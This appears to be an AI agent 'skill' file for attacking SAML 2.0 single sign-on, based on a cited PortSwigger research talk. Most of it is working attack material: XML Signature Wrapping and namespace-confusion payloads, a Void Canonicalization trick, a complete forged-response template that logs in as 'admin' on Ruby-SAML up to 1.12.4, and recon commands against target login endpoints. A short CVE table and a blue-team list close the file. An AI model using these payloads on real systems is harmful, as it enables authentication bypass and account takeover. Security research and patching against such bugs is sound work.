---
name: saml-attacks
description: Invoke this skill when testing a SAML 2.0 SSO integration for signature-verification bypass — XML Signature Wrapping (XSW), attribute pollution (Nokogiri vs. REXML ID resolution), REXML namespace confusion, Void Canonicalization, and forging a Golden SAML Response that passes validation regardless of assertion content. Based on Zakhar Fedotkin's PortSwigger Research "The Fragile Lock" (Black Hat Europe 2025).
trigger: saml, saml attack, saml bypass, xml signature wrapping, xsw, saml authentication bypass, saml xsw, golden saml, void canonicalization, saml raider, ruby saml, saml vulnerability
---

# SAML Authentication Attacks

## SAML Flow Overview

SP-Initiated SAML:
1. User → SP (access protected resource)
2. SP → IdP (SAML authentication request)
3. IdP → SP (signed SAML Assertion via browser)
4. SP validates digital signature → establishes session

Security depends entirely on signature validation quality.

---

## XML Signature Wrapping (XSW)

**Core concept:** Signature verification and assertion processing use *separate* XML parsers or modules. XSW exploits the discrepancy — the signature validates a legitimate element while business logic consumes an injected malicious assertion.

**Classic XSW flow:**
1. Attacker intercepts legitimate signed SAML Response from trusted IdP
2. Injects malicious `<Assertion>` with arbitrary user claims
3. Signature module validates the *real* portion of the XML (passes)
4. SAML processing module reads the *injected* assertion
5. Result: privilege escalation / account takeover

**Getting a valid signature without stealing one:**
- IdP federation metadata — Microsoft Entra ID and Okta publish signed metadata by default (`?sign=true` suffix)
- IdP-signed error responses — Send a malformed `AuthnRequest` with invalid `IssueInstant`; IdP returns a signed error response
- Both sources provide valid `ds:Signature` elements reusable in XSW attacks

```xml
<!-- Malformed request to trigger signed error response -->
<samlp:AuthnRequest
    xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
    ID="INVALID"
    IssueInstant="INVALID"
    Version="INVALID">
</samlp:AuthnRequest>
```

---

## Attribute Pollution Attack

XML namespaces directly influence XPath element identification. Many SAML libraries use `xmlGetProp` (libxml2) which ignores namespaces — when attributes collide by simple name, behavior is undefined.

**Behavior discrepancy:**
```xml
<samlp:Response ID="attack" samlp:ID="ID">  <!-- Nokogiri → ID="attack" -->
<samlp:Response samlp:ID="ID" ID="attack">  <!-- Nokogiri → ID="ID" -->
```

REXML resolves in *opposite order* from libxml2 when namespace prefix is present — same document produces different `ID` values across parsers.

**Attack structure:**
```xml
<samlp:Response ID="attack" samlp:ID="ID">
    <Signature>
        <Reference URI="#ID"/>    <!-- Signature covers element with ID="ID" -->
    </Signature>
    <samlp:Extensions>
        <Assertion ID="#ID"/>     <!-- Validator finds this Assertion -->
    </samlp:Extensions>
    <Assertion ID="evil"/>        <!-- Business logic reads this one -->
</samlp:Response>
```

Attack workflow:
1. Signature module: XPath `//[@ID='id']` (namespace-agnostic) → locates target
2. Business logic: namespace-agnostic `element['ID']` → reads wrong element

---

## REXML Namespace Confusion Without DTDs

REXML treats `xml:` and `xmlns:` as regular attributes (unlike Nokogiri/libxml2 which handle them as reserved). This creates a desync.

**Hide signature from REXML, keep it visible to Nokogiri:**
```xml
<Parent xmlns="http://www.w3.org/2000/09/xmldsig#">
    <Child xml:xmlns="#anything">
        <Signature/>
    </Child>
</Parent>
```

REXML: Signature element invisible to `//ds:Signature` XPath query  
Nokogiri: Signature element found normally

**Inject real signature into Extensions (SAML schema allows this):**
```xml
<samlp:Response>
    <samlp:Extensions>
        <Parent xmlns="http://www.w3.org/2000/09/xmldsig#">
            <Child xml:xmlns="#other">
                <Signature>
                    <SignedInfo>REAL SIGNATURE</SignedInfo>
                </Signature>
            </Child>
        </Parent>
    </samlp:Extensions>
    <Assertion>
        <Signature>
            <SignedInfo>FAKE SIGNATURE</SignedInfo>
        </Signature>
    </Assertion>
</samlp:Response>
```

Ruby-SAML result: REXML finds the real signature in Extensions; Nokogiri processes the fake Assertion signature — bypassed.

---

## Void Canonicalization Technique

**Problem:** After bypassing SignatureValue check, `DigestValue` still fails — Nokogiri's canonicalization removes the Signature element before hash calculation, but if the fake Signature is *inside* the Assertion, the digest must hash a string containing its own value (recursive dependency).

**Solution — Void Canonicalization:** Force the canonicalization process to return an empty string.

Per XML Signature spec, canonicalization must resolve relative URIs. If it encounters an unresolvable relative URI, it *should* error. Most implementations silently continue, treating the output as empty — computing the hash of an empty string.

**Trigger:** Add a relative namespace URI to the Response:
```xml
<samlp:Response xmlns:ns="1">  <!-- "1" is a relative URI — invalid -->
    ...
</samlp:Response>
```

This causes libxml2 canonicalization (used by Nokogiri) to return an empty string.

**SHA-256 hash of empty string:**
```
47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWZG3hSuFU=
```

---

## Golden SAML Response

A SAML Response that **always passes signature validation** regardless of assertion content.

*Naming note:* this reuses the term "Golden SAML" for a different technique than the classic
AD FS Golden SAML persistence attack (stealing the IdP's token-signing certificate private
key to forge assertions offline). No key theft is involved here — the forgery works purely by
abusing a canonicalization parser bug (Void Canonicalization, below). See
`active-directory-attacks` for the classic AD FS token-signing-certificate version.

```xml
<samlp:Response xmlns:ns="1">
    <samlp:Extensions>
        <Parent xmlns="http://www.w3.org/2000/09/xmldsig#">
            <Child xml:xmlns="#other">
                <Signature>
                    <SignedInfo>REAL SIGNATURE</SignedInfo>
                </Signature>
            </Child>
        </Parent>
    </samlp:Extensions>
    <Assertion>
        <Signature>
            <SignedInfo>EMPTY STRING DIGEST VALUE</SignedInfo>
        </Signature>
    </Assertion>
</samlp:Response>
```

**Full exploit chain (Ruby-SAML ≤1.12.4):**
1. Extract enveloped signature from IdP metadata/error response → insert into `samlp:Extensions`
2. `xml:xmlns` attribute declaration hides it from SAML processing module but keeps it for signature validation
3. Fake Signature node in Assertion element — DigestValue = hash of empty string
4. `xmlns:ns="1"` (relative URI) → Void canonicalization throws exception → DigestValue computed over empty string → passes

**Result:** Forge arbitrary SAML assertions and authenticate as any user.

---

## Complete Exploit Template (Ruby-SAML 1.12.4)

```xml
<samlp:Response Consent='urn:oasis:names:tc:SAML:2.0:consent:unspecified' Destination='https://example.com/'
  ID='_b263a07b-265f-479c-00fc-74957l5ecbdf' InResponseTo='_fc4a34b0-7ef8-012e-case-702bcb13bb30'
  IssueInstant='2011-06-22T12:49:30.348Z' Version='2.0' xmlns:samlp='urn:oasis:names:tc:SAML:2.0:protocol'>
  <Issuer xmlns='urn:oasis:names:tc:SAML:2.0:assertion'>https://example.com/</Issuer>
  <samlp:Extensions>
    <Parent xmlns='http://www.w3.org/2000/09/xmldsig#'>
      <Child xml:xmlns='http://www.w3.org/2000/09/xmldsig_#'>
        <Signature><SignedInfo>
          <CanonicalizationMethod Algorithm='http://www.w3.org/2001/10/xml-exc-c14n#'/>
          <SignatureMethod Algorithm='http://www.w3.org/2001/04/xmldsig-more#rsa-sha256'/>
          <Reference URI='#_721b4a5a-d7e1-4861-9754-a9b197b6f9ab'>
            <Transforms>
              <Transform Algorithm='http://www.w3.org/2000/09/xmldsig#enveloped-signature'/>
              <Transform Algorithm='http://www.w3.org/2001/10/xml-exc-c14n#'/>
            </Transforms>
            <DigestMethod Algorithm='http://www.w3.org/2001/04/xmlenc#sha256'/>
            <DigestValue>47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWZG3hSuFU=</DigestValue>
          </Reference>
        </SignedInfo>
        <SignatureValue>...</SignatureValue>   <!-- Real IdP signature from metadata/error -->
        <KeyInfo xmlns='http://www.w3.org/2000/09/xmldsig#'>
          <X509Data><X509Certificate>...</X509Certificate></X509Data>
        </KeyInfo>
        </Signature>
      </Child>
    </Parent>
  </samlp:Extensions>
  <samlp:Status>
    <samlp:StatusCode Value='urn:oasis:names:tc:SAML:2.0:status:Success'/>
  </samlp:Status>
  <saml:Assertion xmlns:a="1" ID='_721b4a5a-d7e1-4861-9754-a9b197b6f9ab'
    IssueInstant='2011-06-22T12:40:30.348Z' Version='2.0'
    xmlns:saml='urn:oasis:names:tc:SAML:2.0:assertion'>
    <Issuer>https://example.com/</Issuer>
    <Signature xmlns='http://www.w3.org/2000/09/xmldsig#'>
      <SignedInfo>
        <CanonicalizationMethod Algorithm='http://www.w3.org/2001/10/xml-exc-c14n#'/>
        <SignatureMethod Algorithm='http://www.w3.org/2001/04/xmldsig-more#rsa-sha256'/>
        <Reference URI='#_721b4a5a-d7e1-4861-9754-a9b197b6f9ab'>
          <Transforms>
            <Transform Algorithm='http://www.w3.org/2000/09/xmldsig#enveloped-signature'/>
            <Transform Algorithm='http://www.w3.org/2001/10/xml-exc-c14n#'/>
          </Transforms>
          <DigestMethod Algorithm='http://www.w3.org/2001/04/xmlenc#sha256'/>
          <DigestValue>47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWZG3hSuFU=</DigestValue>
        </Reference>
      </SignedInfo>
      <SignatureValue>...</SignatureValue>
    </Signature>
    <saml:Subject>
      <saml:NameID Format='urn:oasis:names:tc:SAML:2.0:nameid-format:transient'>admin</saml:NameID>
      <saml:SubjectConfirmation Method='urn:oasis:names:tc:SAML:2.0:cm:bearer'>
        <saml:SubjectConfirmationData NotBefore='2025-04-27T20:04:14Z'
          NotOnOrAfter='2026-04-28T14:21:34Z'
          InResponseTo='_fc4a34b0-7ef8-012e-coae-702bcb13bb30'/>
      </saml:SubjectConfirmation>
    </saml:Subject>
    <saml:Conditions NotBefore='2025-04-27T20:04:14Z' NotOnOrAfter='2026-04-28T14:21:34Z'>
      <saml:AudienceRestriction>
        <saml:Audience>https://localhost/groups/my-group</saml:Audience>
      </saml:AudienceRestriction>
    </saml:Conditions>
    <saml:AttributeStatement>
      <saml:Attribute Name='username' NameFormat='urn:oasis:names:tc:SAML:2.0:attrname-format:uri'>
        <saml:AttributeValue xsi:type='xs:string'>admin</saml:AttributeValue>
      </saml:Attribute>
    </saml:AttributeStatement>
  </saml:Assertion>
</samlp:Response>
```

---

## Tooling

**No Burp Suite in ARTEX's container.** SAML Raider / the XSW extension
(https://github.com/d0ge/XSW) is a BApp-only tool with no headless equivalent — read its
source for the wrapping logic, then build and send the crafted `SAMLResponse` manually:
Python + `lxml` (pip-installable) for the XML manipulation, `base64`/`zlib` for the
SP-initiated Redirect/POST bindings, and `curl`/Python `requests` to submit it.

```bash
# SAMLStorm — a related, separate March-2025 WorkOS disclosure against xml-crypto/Node.js
# SAML libraries (comment-stripping canonicalization — a different bug than the Dec-2025
# Void Canonicalization class above): https://workos.com/blog/samlstorm

# Test for base64-encoded SAMLResponse in POST body
echo '<SAMLResponse>' | base64 -d | xmllint --format -
# xmllint may not be installed in this container — fall back to Python:
# python3 -c "import sys, lxml.etree as ET; print(ET.tostring(ET.fromstring(sys.stdin.buffer.read()), pretty_print=True).decode())"
```

---

## Reconnaissance for SAML Targets

```bash
# Check for SP-initiated SAML endpoint
curl -I https://target.com/users/sign_in   # Look for SAMLRequest redirect
curl -I https://target.com/saml/auth
curl -I https://target.com/auth/saml

# Fetch IdP metadata (signed XML available at this endpoint)
curl "https://login.microsoftonline.com/<tenant-id>/federationmetadata/2007-06/federationmetadata.xml"
curl "https://accounts.google.com/o/saml2/idp?idpid=<ID>"

# Trigger signed error response
python3 -c "
import base64, zlib, urllib.parse
req = '<samlp:AuthnRequest xmlns:samlp=\"urn:oasis:names:tc:SAML:2.0:protocol\" ID=\"INVALID\" IssueInstant=\"INVALID\" Version=\"INVALID\"></samlp:AuthnRequest>'
compressed = zlib.compress(req.encode())[2:-4]
encoded = base64.b64encode(compressed).decode()
print('SAMLRequest=' + urllib.parse.quote(encoded))
"
```

---

## Vulnerable Libraries & Versions

| Library | Vulnerable | Fixed | CVE |
|---------|-----------|-------|-----|
| ruby-saml | ≤ 1.12.4 (all versions before 1.18.0) | 1.18.0 (Dec 2025) | CVE-2025-66567, CVE-2025-66568 |
| php-saml (OneLogin/SAML-Toolkits) | void canonicalization via bundled xmlseclibs | 2.21.1 / 3.8.1 / 4.3.1 — disclosed to the maintainer 2025-08-27, but the actual fix landed Dec 2025 alongside xmlseclibs (not "Aug 2025" — that was only the disclosure date) | CVE-2025-66475 |
| xmlseclibs (Rob Richards) | libxml2 canonicalization vuln | 3.1.4 (2025-12-08) | reported 2025-10-10, same disclosure chain as php-saml above |
| xml-crypto (Node.js) | SAMLStorm — a related but separate March-2025 WorkOS disclosure (comment-stripping canonicalization gap, a different root cause than the Dec-2025 Void Canonicalization class above) | 6.0.1 (backported to 3.2.1, 2.1.6) | CVE-2025-29774, CVE-2025-29775 |
| XMLSec Library (aleksey.com) | Not affected, per "The Fragile Lock" | N/A | N/A |
| Shibboleth xmlsectool | Not affected, per "The Fragile Lock" | N/A | N/A |

The exact CVE-to-library mapping above is reconstructed from secondary sources describing the
same Dec-2025 disclosure batch, not the primary vendor advisories themselves — confirm against
the vendor's own advisory before citing a specific CVE number in a report.

---

## Defense (Blue Team)

- **Strict XML schema validation** — minimal extensibility points in SAML responses
- **Single XML parser** — use one consistent parser for both signature validation and assertion processing
- **Only use signed elements** — verify the signed element is the one being processed
- **Patch immediately** — ruby-saml < 1.18.0 and php-saml with libxml2 canonicalization are fully broken
- **Don't use email domain suffix as access control** — parser discrepancies can bypass domain checks (see email-parser-attacks skill)
- **Monitor for unexpected Assertions** — alert on SAMLResponses containing Extensions elements with Signatures
